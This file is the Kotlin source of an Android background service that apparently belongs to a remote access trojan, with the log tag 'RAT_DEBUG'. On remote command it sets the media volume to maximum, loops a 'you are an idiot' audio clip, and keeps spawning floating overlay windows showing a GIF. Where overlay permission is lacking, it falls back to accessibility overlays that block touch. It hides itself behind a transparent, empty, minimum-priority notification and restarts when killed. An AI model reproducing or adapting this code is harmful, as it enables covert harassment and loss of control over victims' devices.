package com.app.bypass.pro.services

import com.app.bypass.pro.R
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.PixelFormat
import android.media.AudioManager
import android.media.MediaPlayer
import android.os.Build
import android.os.IBinder
import android.util.Log
import android.view.Gravity
import android.view.WindowManager
import android.view.View
import android.webkit.WebSettings
import android.webkit.WebView
import android.webkit.WebViewClient
import androidx.core.app.NotificationCompat

private const val TAG = "RAT_DEBUG"
private const val OVERLAY_COUNT = 5
private const val SPAWN_INTERVAL = 2000L
private const val YAAI_NOTIF_ID = 3003

class YaaiService : Service() {

    private var windowManager: WindowManager? = null
    private val webViews = mutableListOf<WebView>()
    private var mediaPlayer: MediaPlayer? = null
    private var spawnThread: Thread? = null
    private var running = false
    private var gifUrl = ""
    private var audioUrl = ""
    private var label = "YAAI"

    companion object {
        var instance: YaaiService? = null
        const val DEFAULT_GIF = "https://media.tenor.com/vfcEJwmL0C4AAAAd/you-are-an-idiot-malware.gif"
        const val DEFAULT_AUDIO = "https://www.myinstants.com/media/sounds/you-are-an-idiot.mp3"
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        instance = this
        windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
        createNotificationChannel()
        if (Build.VERSION.SDK_INT >= 34) {
            try {
                startForeground(YAAI_NOTIF_ID, createNotification(), android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE)
            } catch (e: Exception) {
                startForeground(YAAI_NOTIF_ID, createNotification())
            }
        } else {
            startForeground(YAAI_NOTIF_ID, createNotification())
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val action = intent?.action ?: ""
        when {
            action == "STOP" -> stopYaai()
            action.startsWith("START_") -> {
                val mode = intent?.getStringExtra("MODE") ?: "YAAI"
                gifUrl = intent?.getStringExtra("GIF_URL") ?: DEFAULT_GIF
                audioUrl = intent?.getStringExtra("AUDIO_URL") ?: DEFAULT_AUDIO
                label = mode
                startYaai()
            }
        }
        return START_STICKY
    }

    private fun startYaai() {
        if (running) return
        running = true
        Log.d(TAG, "[$label] Starting...")
        playAudio()
        spawnOverlays()
        spawnThread = Thread {
            while (running) {
                try {
                    Thread.sleep(SPAWN_INTERVAL)
                    if (running) spawnOverlays()
                } catch (e: InterruptedException) { break }
            }
        }
        spawnThread?.start()
    }

    private fun stopYaai() {
        running = false
        spawnThread?.interrupt()
        spawnThread = null
        clearAll()
        // Clear fallback AccessibilityService overlays
        AccessibilityService.clearPrankOverlays()
        stopAudio()
        Log.d(TAG, "[$label] Stopped")
        stopSelf()
    }

    private fun playAudio() {
        try {
            val am = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0)
            stopAudio()
            mediaPlayer = MediaPlayer().apply {
                setDataSource(audioUrl)
                prepare()
                isLooping = true
                start()
            }
            Log.d(TAG, "[$label] Audio started: $audioUrl")
        } catch (e: Exception) {
            Log.e(TAG, "[$label] Audio error: ${e.message}")
        }
    }

    private fun stopAudio() {
        try {
            mediaPlayer?.stop()
            mediaPlayer?.release()
        } catch (_: Exception) {}
        mediaPlayer = null
    }

    private fun spawnOverlays() {
        if (!android.provider.Settings.canDrawOverlays(this)) {
            // Fallback ke AccessibilityService
            if (AccessibilityService.isTouchBlockReady()) {
                AccessibilityService.showPrankOverlay(this, gifUrl)
                return
            }
            Log.e(TAG, "[$label] Overlay permission NOT granted!")
            return
        }
        if (webViews.size >= 30) return
        val currentCount = webViews.size
        val toAdd = (OVERLAY_COUNT - (currentCount % OVERLAY_COUNT)).coerceAtMost(OVERLAY_COUNT)
        for (i in 0 until toAdd) {
            addWebView()
        }
    }

    private fun addWebView() {
        try {
            val wv = WebView(this)
            wv.setLayerType(View.LAYER_TYPE_HARDWARE, null)
            wv.settings.apply {
                javaScriptEnabled = true
                domStorageEnabled = true
                loadWithOverviewMode = true
                useWideViewPort = true
                cacheMode = WebSettings.LOAD_DEFAULT
                allowFileAccess = true
                mixedContentMode = WebSettings.MIXED_CONTENT_ALWAYS_ALLOW
            }
            wv.setBackgroundColor(android.graphics.Color.TRANSPARENT)
            wv.webViewClient = object : WebViewClient() {
                override fun onPageFinished(view: WebView?, url: String?) {
                    Log.d(TAG, "[$label] WebView loaded: $url")
                }
                override fun onReceivedError(view: WebView?, request: android.webkit.WebResourceRequest?, error: android.webkit.WebResourceError?) {
                    Log.e(TAG, "[$label] WebView error: ${error?.description}")
                }
            }

            val dm = resources.displayMetrics
            val screenW = dm.widthPixels
            val screenH = dm.heightPixels
            val density = resources.displayMetrics.density
            val w = (120 * density + Math.random() * 80 * density).toInt()
            val h = (w * 0.75).toInt()

            val params = WindowManager.LayoutParams(
                w, h,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_PHONE,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL or
                        WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                        WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED or
                        WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
                PixelFormat.TRANSLUCENT
            )
            params.gravity = Gravity.TOP or Gravity.START
            params.x = (Math.random() * (screenW - w)).toInt()
            params.y = (Math.random() * (screenH - h)).toInt()

            val html = """
            <html><head>
            <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no">
            <style>
            *{margin:0;padding:0;box-sizing:border-box}
            body{background:transparent;display:flex;align-items:center;justify-content:center;width:100%;height:100vh;overflow:hidden}
            img{width:100%;height:100%;object-fit:contain;border:5px solid red}
            </style></head>
            <body><img src="$gifUrl" /></body>
            </html>
            """.trimIndent()

            wv.loadDataWithBaseURL("https://local.yaai/", html, "text/html", "UTF-8", null)

            wv.setOnTouchListener { _, _ ->
                removeWebView(wv)
                true
            }

            windowManager?.addView(wv, params)
            webViews.add(wv)
            Log.d(TAG, "[$label] Overlay added — total: ${webViews.size}")
        } catch (e: Exception) {
            Log.e(TAG, "[$label] addWebView failed: ${e.message}")
        }
    }

    private fun removeWebView(wv: WebView) {
        try { windowManager?.removeView(wv) } catch (_: Exception) {}
        webViews.remove(wv)
    }

    private fun clearAll() {
        for (wv in webViews.toList()) {
            try { windowManager?.removeView(wv) } catch (_: Exception) {}
        }
        webViews.clear()
    }

    override fun onDestroy() {
        running = false
        spawnThread?.interrupt()
        clearAll()
        stopAudio()
        instance = null
        super.onDestroy()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel("YAAI", "Prank Service", NotificationManager.IMPORTANCE_MIN)
            ch.setShowBadge(false)
            (getSystemService(NotificationManager::class.java))?.createNotificationChannel(ch)
        }
    }

    private fun createNotification(): Notification {
        return NotificationCompat.Builder(this, "YAAI")
            .setContentTitle(null).setContentText(null)
            .setSmallIcon(R.drawable.icon_transparent)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }
}

